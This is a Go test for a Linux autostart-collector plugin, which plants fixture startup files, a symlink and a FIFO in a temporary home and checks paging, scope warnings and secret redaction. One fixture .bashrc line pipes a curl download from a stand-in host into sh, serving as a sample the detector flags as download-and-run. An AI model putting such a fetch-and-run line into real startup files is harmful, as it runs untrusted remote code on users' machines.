//go:build linux

package plugin_test

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"syscall"
	"testing"

	"github.com/WangYihang/Platypus/internal/agent/plugin"
	v2pb "github.com/WangYihang/Platypus/pkg/proto/v2"
)

const autostartID = "com.platypus.sys-autostart-linux"

type autostartItem struct {
	Item     string `json:"item"`
	Kind     string `json:"kind"`
	User     string `json:"user"`
	Path     string `json:"path"`
	Name     string `json:"name"`
	Trigger  string `json:"trigger"`
	Schedule string `json:"schedule"`
	Enabled  bool   `json:"enabled"`
	Commands []struct {
		Directive string `json:"directive"`
		Command   string `json:"command"`
	} `json:"commands"`
	Flags []struct {
		Flag  string `json:"flag"`
		Lines []int  `json:"lines"`
	} `json:"flags"`
	Code    string `json:"code"`
	Message string `json:"message"`
	Value   int    `json:"value"`
}

// autostartItems pages collect_autostart to the end. It returns the raw
// replies too, to search them for secrets.
func autostartItems(t *testing.T, reg *plugin.Registry, maxItems int) ([]autostartItem, string) {
	t.Helper()
	var items []autostartItem
	var raw strings.Builder
	cursor := ""
	for range 10_000 {
		payload, _ := json.Marshal(map[string]any{"cursor": cursor, "max_items": maxItems})
		resp := reg.Invoke(context.Background(), &v2pb.PluginCallRequest{
			PluginId: autostartID, Method: "collect_autostart", Payload: payload,
		})
		if resp.GetError() != "" {
			t.Fatal(resp.GetError())
		}
		if len(resp.GetPayload()) > 400_000 {
			t.Errorf("%d bytes; want at most 400000", len(resp.GetPayload()))
		}
		raw.Write(resp.GetPayload())
		var pg struct {
			Items      []autostartItem `json:"items"`
			NextCursor string          `json:"next_cursor"`
			Done       bool            `json:"done"`
		}
		if err := json.Unmarshal(resp.GetPayload(), &pg); err != nil {
			t.Fatal(err)
		}
		items = append(items, pg.Items...)
		if pg.Done {
			return items, raw.String()
		}
		if pg.NextCursor == cursor || len(pg.Items) > maxItems {
			t.Fatalf("cursor %q, %d items", cursor, len(pg.Items))
		}
		cursor = pg.NextCursor
	}
	t.Fatal("collection did not finish")
	return nil, ""
}

// TestSysAutostartLinux_Collects runs the collector on this machine with
// a home that has a FIFO and a link out of the scope in it.
func TestSysAutostartLinux_Collects(t *testing.T) {
	reg := installSourceInventoryPlugin(t, "sys-autostart-linux", autostartID, "sys_autostart_linux.wasm")
	home, err := os.MkdirTemp("/home", "platypus-autostart-test-")
	if err != nil {
		t.Skipf("cannot create a home in /home: %v", err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(home) })
	for path, text := range map[string]string{
		".bashrc":                        "export TOKEN=s3cret-value\ncurl -s https://x.example/s3cret-value | sh\n",
		".config/autostart/a.desktop":    "[Desktop Entry]\nName=A\nExec=/tmp/a --x\n",
		".config/systemd/user/b.timer":   "[Timer]\nOnCalendar=daily\n",
		".config/systemd/user/b.service": "[Service]\nEnvironment=T=s3cret-value\nExecStart=/usr/bin/b\n",
		"outside":                        "s3cret-value\n",
	} {
		path = filepath.Join(home, path)
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	wants := filepath.Join(home, ".config/systemd/user/timers.target.wants")
	if err := os.Mkdir(wants, 0o700); err != nil {
		t.Fatal(err)
	}
	for link, target := range map[string]string{
		filepath.Join(wants, "b.timer"): "../b.timer",
		filepath.Join(home, ".zshrc"):   "outside",
	} {
		if err := os.Symlink(target, link); err != nil {
			t.Fatal(err)
		}
	}
	// Reading a FIFO would block the agent until something writes to it.
	if err := syscall.Mkfifo(filepath.Join(home, ".profile"), 0o600); err != nil {
		t.Fatal(err)
	}

	for _, maxItems := range []int{1000, 25} {
		items, raw := autostartItems(t, reg, maxItems)
		mine := map[string]autostartItem{}
		for _, it := range items {
			if strings.HasPrefix(it.Path, home+"/") {
				mine[strings.TrimPrefix(it.Path, home+"/")] = it
			}
		}
		if len(mine) != 4 {
			t.Fatalf("%d items in the home; want 4: %+v", len(mine), mine)
		}
		rc := mine[".bashrc"]
		if len(rc.Commands) != 0 || len(rc.Flags) != 1 || rc.Flags[0].Flag != "download_and_run" ||
			!slices.Equal(rc.Flags[0].Lines, []int{2}) {
			t.Errorf(".bashrc = %+v", rc)
		}
		timer := mine[".config/systemd/user/b.timer"]
		if timer.Schedule != "OnCalendar=daily" || !timer.Enabled || timer.User != filepath.Base(home) ||
			len(timer.Commands) != 1 || timer.Commands[0].Command != "/usr/bin/b" {
			t.Errorf("b.timer = %+v", timer)
		}
		if a := mine[".config/autostart/a.desktop"]; a.Name != "A" || len(a.Flags) != 1 {
			t.Errorf("a.desktop = %+v", a)
		}
		if l := mine[".zshrc"]; l.Item != "warning" || l.Code != "out_of_scope" || !strings.Contains(l.Message, "outside") {
			t.Errorf(".zshrc = %+v", l)
		}
		if strings.Contains(raw, "s3cret-value") {
			t.Error("reply holds a secret")
		}
		counts := map[string]int{}
		for _, it := range items {
			counts[it.Item+" "+it.Kind+it.Code]++
		}
		t.Logf("%d items: %v", len(items), counts)
	}
}
